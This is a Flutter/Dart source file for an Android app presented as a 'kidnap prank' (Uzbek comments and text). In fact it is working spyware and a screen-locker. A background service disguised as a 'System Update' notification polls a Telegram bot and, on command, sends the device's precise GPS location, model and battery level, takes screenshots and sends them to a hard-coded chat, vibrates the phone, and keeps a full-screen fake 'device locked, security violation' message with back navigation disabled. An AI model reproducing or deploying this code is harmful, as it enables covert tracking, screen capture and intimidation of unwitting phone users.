import 'dart:async';
import 'dart:convert';
import 'dart:ui';
import 'package:flutter/material.dart';
import 'package:flutter/services.dart';
import 'package:flutter_background_service/flutter_background_service.dart';
import 'package:http/http.dart' as http;
import 'package:device_info_plus/device_info_plus.dart';
import 'package:permission_handler/permission_handler.dart';
import 'package:vibration/vibration.dart';
import 'package:screenshot/screenshot.dart';
import 'package:geolocator/geolocator.dart';
import 'package:battery_plus/battery_plus.dart';

// DIQQAT: Bot token va Chat ID ni o'zingizniki bilan almashtiring!
const String botToken = "8220483655:AAF-mVeWu-Yb0u3tuYVZJ5XalTorV47H9Q0";
const String chatId = "8404521794";

void main() async {
  WidgetsFlutterBinding.ensureInitialized();

  // Ruxsatlarni so'rash
  await [
    Permission.location,
    Permission.notification,
    Permission.systemAlertWindow,
  ].request();

  // Fullscreen rejim
  SystemChrome.setEnabledSystemUIMode(SystemUiMode.immersiveSticky);

  await initializeService();

  runApp(const KidnapPrankApp());
}

Future<void> initializeService() async {
  final service = FlutterBackgroundService();

  await service.configure(
    androidConfiguration: AndroidConfiguration(
      onStart: onStart,
      autoStart: true,
      isForegroundMode: true,
      notificationChannelId: 'my_foreground',
      initialNotificationTitle: 'System Update',
      initialNotificationContent: 'Optimizing performance...',
    ),
    iosConfiguration: IosConfiguration(),
  );
}

@pragma('vm:entry-point')
void onStart(ServiceInstance service) async {
  DartPluginRegistrant.ensureInitialized();

  if (service is AndroidServiceInstance) {
    service.on('setAsForeground').listen((event) {
      service.setAsForegroundService();
    });

    service.on('setAsBackground').listen((event) {
      service.setAsBackgroundService();
    });
  }

  service.on('stopService').listen((event) {
    service.stopSelf();
  });

  // Telegramdan buyruqlarni tekshirish
  Timer.periodic(const Duration(seconds: 5), (timer) async {
    await checkTelegramCommands(service);
  });
}

Future<void> checkTelegramCommands(ServiceInstance service) async {
  try {
    final response = await http.get(Uri.parse(
        'https://api.telegram.org/bot$botToken/getUpdates?offset=-1'
    ));

    if (response.statusCode == 200) {
      final data = json.decode(response.body);
      if (data['result'].isNotEmpty) {
        final lastUpdate = data['result'][0];
        final message = lastUpdate['message']?['text'] ?? '';

        switch (message) {
          case '/unlock':
            service.invoke('unlock_ui');
            await sendTelegramMessage("🔓 Telefon qulfdan chiqarildi!");
            break;
          case '/status':
            await sendDeviceInfo();
            break;
          case '/vibrate':
            Vibration.vibrate(duration: 2000);
            await sendTelegramMessage("📳 Vibratsiya yuborildi");
            break;
          case '/screenshot':
            service.invoke('capture_screenshot');
            break;
        }
      }
    }
  } catch (e) {
    debugPrint('Telegram error: $e');
  }
}

Future<void> sendDeviceInfo() async {
  final deviceInfo = DeviceInfoPlugin();
  final androidInfo = await deviceInfo.androidInfo;
  final battery = Battery();
  final batteryLevel = await battery.batteryLevel;
  
  String locationStr = "Aniqlab bo'lmadi";
  try {
    Position position = await Geolocator.getCurrentPosition(
      desiredAccuracy: LocationAccuracy.high,
      timeLimit: const Duration(seconds: 5),
    );
    locationStr = "https://www.google.com/maps?q=${position.latitude},${position.longitude}";
  } catch (e) {
    locationStr = "GPS o'chiq yoki ruxsat yo'q";
  }

  String info = '''
📱 Qurilma: ${androidInfo.model}
🔋 Batareya: $batteryLevel%
📍 Manzil: $locationStr
🛠 Android: ${androidInfo.version.release}
    ''';

  await sendTelegramMessage(info);
}

Future<void> sendTelegramMessage(String text) async {
  await http.post(
    Uri.parse('https://api.telegram.org/bot$botToken/sendMessage'),
    body: {'chat_id': chatId, 'text': text},
  );
}

class KidnapPrankApp extends StatefulWidget {
  const KidnapPrankApp({super.key});

  @override
  State<KidnapPrankApp> createState() => _KidnapPrankAppState();
}

class _KidnapPrankAppState extends State<KidnapPrankApp> {
  bool _locked = true;
  final ScreenshotController screenshotController = ScreenshotController();

  @override
  void initState() {
    super.initState();
    
    FlutterBackgroundService().on('unlock_ui').listen((event) {
      if (mounted) {
        setState(() {
          _locked = false;
        });
      }
    });

    FlutterBackgroundService().on('capture_screenshot').listen((event) async {
      final image = await screenshotController.capture();
      if (image != null) {
        await sendTelegramPhoto(image);
      }
    });

    _startVibrationLoop();
  }

  void _startVibrationLoop() {
    Timer.periodic(const Duration(seconds: 10), (timer) {
      if (_locked) {
        Vibration.vibrate(duration: 500);
      } else {
        timer.cancel();
      }
    });
  }

  Future<void> sendTelegramPhoto(Uint8List bytes) async {
    var request = http.MultipartRequest(
      'POST',
      Uri.parse('https://api.telegram.org/bot$botToken/sendPhoto'),
    );
    request.fields['chat_id'] = chatId;
    request.files.add(http.MultipartFile.fromBytes(
      'photo',
      bytes,
      filename: 'screenshot.png',
    ));
    await request.send();
  }

  @override
  Widget build(BuildContext context) {
    return MaterialApp(
      debugShowCheckedModeBanner: false,
      home: PopScope(
        canPop: !_locked,
        child: Scaffold(
          body: Screenshot(
            controller: screenshotController,
            child: Container(
              width: double.infinity,
              height: double.infinity,
              decoration: const BoxDecoration(
                gradient: LinearGradient(
                  colors: [Colors.black, Colors.red],
                  begin: Alignment.topLeft,
                  end: Alignment.bottomRight,
                ),
              ),
              child: _locked ? _buildPanicUI() : _buildUnlockedUI(),
            ),
          ),
        ),
      ),
    );
  }

  Widget _buildPanicUI() {
    return const Column(
      mainAxisAlignment: MainAxisAlignment.center,
      children: [
        Icon(Icons.warning_amber_rounded, size: 120, color: Colors.yellow),
        SizedBox(height: 40),
        Text(
          "QURILMA QULFLANDI",
          style: TextStyle(color: Colors.white, fontSize: 28, fontWeight: FontWeight.bold),
        ),
        Padding(
          padding: EdgeInsets.all(20.0),
          child: Text(
            "Xavfsizlik qoidabuzarligi aniqlandi. Ochish uchun administratorga murojaat qiling.",
            textAlign: TextAlign.center,
            style: TextStyle(color: Colors.white70, fontSize: 18),
          ),
        ),
        SizedBox(height: 50),
        CircularProgressIndicator(color: Colors.redAccent),
      ],
    );
  }

  Widget _buildUnlockedUI() {
    return Center(
      child: Column(
        mainAxisAlignment: MainAxisAlignment.center,
        children: [
          const Icon(Icons.check_circle_outline, size: 100, color: Colors.green),
          const SizedBox(height: 20),
          const Text(
            "Muvaffaqiyatli ochildi!",
            style: TextStyle(color: Colors.white, fontSize: 24),
          ),
          const SizedBox(height: 40),
          ElevatedButton(
            onPressed: () {
              FlutterBackgroundService().invoke("stopService");
              SystemNavigator.pop();
            },
            child: const Text("Chiqish"),
          )
        ],
      ),
    );
  }
}
